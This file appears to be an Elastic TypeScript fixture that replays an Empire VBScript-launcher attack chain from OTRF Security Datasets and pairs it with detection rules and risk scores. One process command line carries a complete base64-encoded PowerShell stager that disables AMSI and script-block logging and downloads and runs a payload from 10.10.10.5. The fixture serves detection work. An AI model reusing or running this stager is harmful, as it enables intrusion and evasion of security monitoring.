/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import type { FpTpChainDefinition, FpTpChainParentProcess, FpTpChainProcess } from '../../world';

export const OTRF_SCENARIO_KEY = 'otrf-empire-launcher-vbs';

export const OTRF_SOURCE_REF =
  'https://github.com/OTRF/Security-Datasets/tree/master/datasets/atomic/windows/execution/host';

export const OTRF_HOST = 'WS-OPS-031';

export const OTRF_USER = 'm.daniels';

export const OTRF_ATTACK_ID = 'ad-fp-tp-ws-ops-031-attack';

export const OTRF_C2_IP = '10.10.10.5';

/** The user's shell, which opened the script from the desktop. Its own parent is not in the source. */
export const EXPLORER_PARENT: FpTpChainParentProcess = {
  name: 'explorer.exe',
  pid: 5728,
  executable: 'C:\\Windows\\explorer.exe',
};

const parentOf = ({ name, pid, executable }: FpTpChainProcess): FpTpChainParentProcess => ({
  name,
  pid,
  executable,
});

const WSCRIPT: FpTpChainProcess = {
  name: 'wscript.exe',
  pid: 2440,
  executable: 'C:\\Windows\\System32\\wscript.exe',
  commandLine:
    '"C:\\windows\\System32\\WScript.exe" "C:\\Users\\m.daniels\\Desktop\\launcher.vbs" ',
  parent: EXPLORER_PARENT,
};

const STAGER: FpTpChainProcess = {
  name: 'powershell.exe',
  pid: 2316,
  executable: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
  commandLine:
    '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -noP -sta -w 1 -enc  SQBmACgAJABQAFMAVgBFAFIAUwBpAE8AbgBUAGEAQgBsAEUALgBQAFMAVgBFAHIAUwBJAE8AbgAuAE0AYQBqAE8AUgAgAC0AZwBFACAAMwApAHsAJAA2ADgANgA2AD0AWwByAEUARgBdAC4AQQBTAHMARQBNAGIATABZAC4ARwBlAHQAVABZAFAARQAoACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAFUAdABpAGwAcwAnACkALgAiAEcARQB0AEYAaQBlAGAATABEACIAKAAnAGMAYQBjAGgAZQBkAEcAcgBvAHUAcABQAG8AbABpAGMAeQBTAGUAdAB0AGkAbgBnAHMAJwAsACcATgAnACsAJwBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwBJAGYAKAAkADYAOAA2ADYAKQB7ACQAMQBmAGUANwA9ACQANgA4ADYANgAuAEcAZQB0AFYAYQBMAFUARQAoACQAbgBVAGwATAApADsASQBmACgAJAAxAEYARQA3AFsAJwBTAGMAcgBpAHAAdABCACcAKwAnAGwAbwBjAGsATABvAGcAZwBpAG4AZwAnAF0AKQB7ACQAMQBGAEUANwBbACcAUwBjAHIAaQBwAHQAQgAnACsAJwBsAG8AYwBrAEwAbwBnAGcAaQBuAGcAJwBdAFsAJwBFAG4AYQBiAGwAZQBTAGMAcgBpAHAAdABCACcAKwAnAGwAbwBjAGsATABvAGcAZwBpAG4AZwAnAF0APQAwADsAJAAxAEYAZQA3AFsAJwBTAGMAcgBpAHAAdABCACcAKwAnAGwAbwBjAGsATABvAGcAZwBpAG4AZwAnAF0AWwAnAEUAbgBhAGIAbABlAFMAYwByAGkAcAB0AEIAbABvAGMAawBJAG4AdgBvAGMAYQB0AGkAbwBuAEwAbwBnAGcAaQBuAGcAJwBdAD0AMAB9ACQAdgBBAGwAPQBbAEMAbwBsAGwARQBjAHQASQBPAG4AcwAuAEcARQBOAGUAcgBJAEMALgBEAEkAYwBUAEkATwBuAGEAcgBZAFsAUwB0AHIASQBuAGcALABTAFkAcwBUAEUAbQAuAE8AYgBKAEUAYwB0AF0AXQA6ADoAbgBlAHcAKAApADsAJABWAGEAbAAuAEEAZABkACgAJwBFAG4AYQBiAGwAZQBTAGMAcgBpAHAAdABCACcAKwAnAGwAbwBjAGsATABvAGcAZwBpAG4AZwAnACwAMAApADsAJAB2AGEAbAAuAEEAZABkACgAJwBFAG4AYQBiAGwAZQBTAGMAcgBpAHAAdABCAGwAbwBjAGsASQBuAHYAbwBjAGEAdABpAG8AbgBMAG8AZwBnAGkAbgBnACcALAAwACkAOwAkADEARgBFADcAWwAnAEgASwBFAFkAXwBMAE8AQwBBAEwAXwBNAEEAQwBIAEkATgBFAFwAUwBvAGYAdAB3AGEAcgBlAFwAUABvAGwAaQBjAGkAZQBzAFwATQBpAGMAcgBvAHMAbwBmAHQAXABXAGkAbgBkAG8AdwBzAFwAUABvAHcAZQByAFMAaABlAGwAbABcAFMAYwByAGkAcAB0AEIAJwArACcAbABvAGMAawBMAG8AZwBnAGkAbgBnACcAXQA9ACQAVgBhAGwAfQBFAGwAUwBFAHsAWwBTAEMAUgBpAHAAdABCAGwATwBDAGsAXQAuACIARwBlAFQARgBJAEUAYABsAEQAIgAoACcAcwBpAGcAbgBhAHQAdQByAGUAcwAnACwAJwBOACcAKwAnAG8AbgBQAHUAYgBsAGkAYwAsAFMAdABhAHQAaQBjACcAKQAuAFMARQBUAFYAYQBsAHUARQAoACQATgBVAEwATAAsACgATgBlAHcALQBPAEIAagBFAGMAVAAgAEMAbwBMAGwAZQBjAHQAaQBvAG4AcwAuAEcAZQBuAEUAUgBJAGMALgBIAGEAUwBIAFMARQB0AFsAUwBUAFIASQBuAGcAXQApACkAfQAkAFIAZQBmAD0AWwBSAGUARgBdAC4AQQBzAHMAZQBNAEIAbABZAC4ARwBFAFQAVAB5AHAARQAoACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAbQBzAGkAJwArACcAVQB0AGkAbABzACcAKQA7ACQAUgBFAGYALgBHAGUAVABGAEkARQBMAGQAKAAnAGEAbQBzAGkASQBuAGkAdABGACcAKwAnAGEAaQBsAGUAZAAnACwAJwBOAG8AbgBQAHUAYgBsAGkAYwAsAFMAdABhAHQAaQBjACcAKQAuAFMAZQBUAFYAYQBMAFUARQAoACQAbgB1AGwATAAsACQAdABSAFUARQApADsAfQA7AFsAUwBZAHMAVABlAG0ALgBOAEUAdAAuAFMARQByAHYAaQBDAGUAUABvAEkATgBUAE0AQQBuAGEARwBFAFIAXQA6ADoARQB4AFAAZQBjAHQAMQAwADAAQwBPAG4AdABpAG4AVQBlAD0AMAA7ACQARgA5ADQARQA9AE4AZQB3AC0ATwBiAEoARQBDAHQAIABTAFkAcwBUAEUATQAuAE4AZQBUAC4AVwBlAGIAQwBMAGkAZQBuAFQAOwAkAHUAPQAnAE0AbwB6AGkAbABsAGEALwA1AC4AMAAgACgAVwBpAG4AZABvAHcAcwAgAE4AVAAgADYALgAxADsAIABXAE8AVwA2ADQAOwAgAFQAcgBpAGQAZQBuAHQALwA3AC4AMAA7ACAAcgB2ADoAMQAxAC4AMAApACAAbABpAGsAZQAgAEcAZQBjAGsAbwAnADsAJABzAGUAcgA9ACQAKABbAFQAZQB4AFQALgBFAG4AQwBPAEQAaQBOAGcAXQA6ADoAVQBOAEkAYwBPAEQARQAuAEcAZQB0AFMAdAByAGkATgBHACgAWwBDAE8AbgB2AEUAUgBUAF0AOgA6AEYAUgBvAE0AQgBBAHMARQA2ADQAUwB0AHIAaQBOAGcAKAAnAGEAQQBCADAAQQBIAFEAQQBjAEEAQQA2AEEAQwA4AEEATAB3AEEAeABBAEQAQQBBAEwAZwBBAHgAQQBEAEEAQQBMAGcAQQB4AEEARABBAEEATABnAEEAMQBBAEEAPQA9ACcAKQApACkAOwAkAHQAPQAnAC8AbgBlAHcAcwAuAHAAaABwACcAOwAkAGYAOQA0AEUALgBIAEUAYQBkAGUAcgBTAC4AQQBEAGQAKAAnAFUAcwBlAHIALQBBAGcAZQBuAHQAJwAsACQAdQApADsAJABmADkANABlAC4AUABSAE8AeABZAD0AWwBTAFkAcwB0AGUATQAuAE4AZQB0AC4AVwBFAGIAUgBFAFEAdQBFAHMAdABdADoAOgBEAGUARgBBAFUATAB0AFcARQBCAFAAUgBPAFgAeQA7ACQARgA5ADQARQAuAFAAcgBPAFgAWQAuAEMAUgBlAEQAZQBuAHQASQBhAEwAUwAgAD0AIABbAFMAWQBTAFQAZQBNAC4ATgBlAHQALgBDAHIARQBkAGUATgBUAGkAQQBsAEMAQQBjAGgAZQBdADoAOgBEAGUAZgBBAHUAbAB0AE4ARQB0AHcATwBSAGsAQwByAGUARABFAE4AdABpAGEAbABTADsAJABTAGMAcgBpAHAAdAA6AFAAcgBvAHgAeQAgAD0AIAAkAGYAOQA0AGUALgBQAHIAbwB4AHkAOwAkAEsAPQBbAFMAeQBTAHQAZQBtAC4AVABlAHgAdAAuAEUAbgBDAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkALgBHAGUAdABCAHkAdABlAFMAKAAnADMAKwBZAG0AYwBuACkAcwAwAHIAOAA9ACMAZAB4AFoANgA1ADsAfQBPACUAfABMAGwASABpAH4AZgB7AHoAQgAnACkAOwAkAFIAPQB7ACQARAAsACQASwA9ACQAQQByAGcAcwA7ACQAUwA9ADAALgAuADIANQA1ADsAMAAuAC4AMgA1ADUAfAAlAHsAJABKAD0AKAAkAEoAKwAkAFMAWwAkAF8AXQArACQASwBbACQAXwAlACQASwAuAEMATwBVAG4AdABdACkAJQAyADUANgA7ACQAUwBbACQAXwBdACwAJABTAFsAJABKAF0APQAkAFMAWwAkAEoAXQAsACQAUwBbACQAXwBdAH0AOwAkAEQAfAAlAHsAJABJAD0AKAAkAEkAKwAxACkAJQAyADUANgA7ACQASAA9ACgAJABIACsAJABTAFsAJABJAF0AKQAlADIANQA2ADsAJABTAFsAJABJAF0ALAAkAFMAWwAkAEgAXQA9ACQAUwBbACQASABdACwAJABTAFsAJABJAF0AOwAkAF8ALQBiAFgAbwByACQAUwBbACgAJABTAFsAJABJAF0AKwAkAFMAWwAkAEgAXQApACUAMgA1ADYAXQB9AH0AOwAkAEYAOQA0AEUALgBIAGUAQQBEAGUAUgBTAC4AQQBkAGQAKAAiAEMAbwBvAGsAaQBlACIALAAiAEoAUQBPAEgAdQBEAEcAcgBOAEwARwBlAE8AUAB5AGwAPQBFADIASAB6AGoANgAxAGwAdQBpADcAaABXAE0AWQBRAGUANgAzAFcAVQB3AHMAMAB6AFoAOAA9ACIAKQA7ACQAZABhAHQAQQA9ACQAZgA5ADQARQAuAEQATwBXAG4ATABvAEEARABEAGEAdABhACgAJABzAGUAUgArACQAdAApADsAJABJAHYAPQAkAGQAYQB0AGEAWwAwAC4ALgAzAF0AOwAkAGQAQQB0AEEAPQAkAEQAYQB0AGEAWwA0AC4ALgAkAGQAYQBUAEEALgBsAGUAbgBHAFQASABdADsALQBqAG8ASQBOAFsAQwBIAEEAcgBbAF0AXQAoACYAIAAkAFIAIAAkAGQAYQBUAEEAIAAoACQASQBWACsAJABLACkAKQB8AEkARQBYAA==',
  parent: parentOf(WSCRIPT),
};

const CONHOST: FpTpChainProcess = {
  name: 'conhost.exe',
  pid: 7700,
  executable: 'C:\\Windows\\System32\\conhost.exe',
  commandLine: '\\??\\C:\\windows\\system32\\conhost.exe 0xffffffff -ForceV1',
  parent: parentOf(STAGER),
};

const WHOAMI: FpTpChainProcess = {
  name: 'whoami.exe',
  pid: 9152,
  executable: 'C:\\Windows\\System32\\whoami.exe',
  commandLine: '"C:\\windows\\system32\\whoami.exe"',
  parent: parentOf(STAGER),
};

/**
 * An Empire VBScript launcher from the OTRF Security Datasets (MIT), replayed from its Sysmon
 * process and network events with command lines verbatim apart from the user name. The user
 * opens `launcher.vbs` from the desktop; `wscript.exe` starts PowerShell with an encoded
 * stager that turns off script-block logging and AMSI and downloads the next stage over plain
 * HTTP from a numeric address; the session then runs `whoami.exe`.
 */
export const OTRF_CHAIN: FpTpChainDefinition = {
  key: OTRF_SCENARIO_KEY,
  host: { name: OTRF_HOST, os: { type: 'windows', name: 'Windows 10' } },
  user: { name: OTRF_USER, domain: 'CORP' },
  attack: {
    id: OTRF_ATTACK_ID,
    title:
      'VBScript launcher started encoded PowerShell that disabled script logging and called back over HTTP',
    summaryMarkdown:
      'wscript.exe ran launcher.vbs from the user desktop and started powershell.exe with an encoded command that turned off script-block logging and AMSI, connected to 10.10.10.5 on port 80, and ran whoami.exe.',
    detailsMarkdown: `On {{ host.name ${OTRF_HOST} }}, {{ user.name ${OTRF_USER} }} opened C:\\Users\\${OTRF_USER}\\Desktop\\launcher.vbs, and wscript.exe started powershell.exe -noP -sta -w 1 -enc with a 5 KB encoded command. The decoded command sets amsiInitFailed, turns off script-block logging through cachedGroupPolicySettings, and downloads /news.php from ${OTRF_C2_IP} with System.Net.WebClient, decrypting the reply with RC4 and running it. Four seconds later powershell.exe connected to ${OTRF_C2_IP}:80, and it ran whoami.exe within half a minute.`,
    tactics: ['Execution', 'Defense Evasion', 'Command and Control', 'Discovery'],
  },
  events: [
    { key: 'wscript', category: 'process', offsetSeconds: 0, process: WSCRIPT },
    { key: 'stager', category: 'process', offsetSeconds: 1, process: STAGER },
    { key: 'conhost', category: 'process', offsetSeconds: 1, process: CONHOST },
    {
      key: 'c2-http',
      category: 'network',
      offsetSeconds: 5,
      process: STAGER,
      destination: { domain: OTRF_C2_IP, ip: OTRF_C2_IP, port: 80 },
    },
    { key: 'whoami', category: 'process', offsetSeconds: 28, process: WHOAMI },
  ],
  stages: [
    {
      key: 'script-host',
      ruleName: 'Windows Script Host Ran a Script from the User Desktop',
      severity: 'medium',
      riskScore: 47,
      reason: 'explorer.exe started wscript.exe with launcher.vbs from the Desktop folder',
      eventKeys: ['wscript'],
    },
    {
      key: 'encoded-powershell',
      ruleName: 'Encoded PowerShell Started by Windows Script Host',
      severity: 'high',
      riskScore: 73,
      reason: 'wscript.exe started a hidden powershell.exe with an encoded command',
      eventKeys: ['stager', 'conhost'],
    },
    {
      key: 'http-callback',
      ruleName: 'PowerShell Connection to a Numeric Address over HTTP',
      severity: 'medium',
      riskScore: 47,
      reason: 'powershell.exe connected to 10.10.10.5 on port 80 seconds after it started',
      eventKeys: ['c2-http'],
    },
    {
      key: 'whoami',
      ruleName: 'Account Discovery via whoami from PowerShell',
      severity: 'low',
      riskScore: 21,
      reason: 'powershell.exe ran whoami.exe',
      eventKeys: ['whoami'],
    },
  ],
};
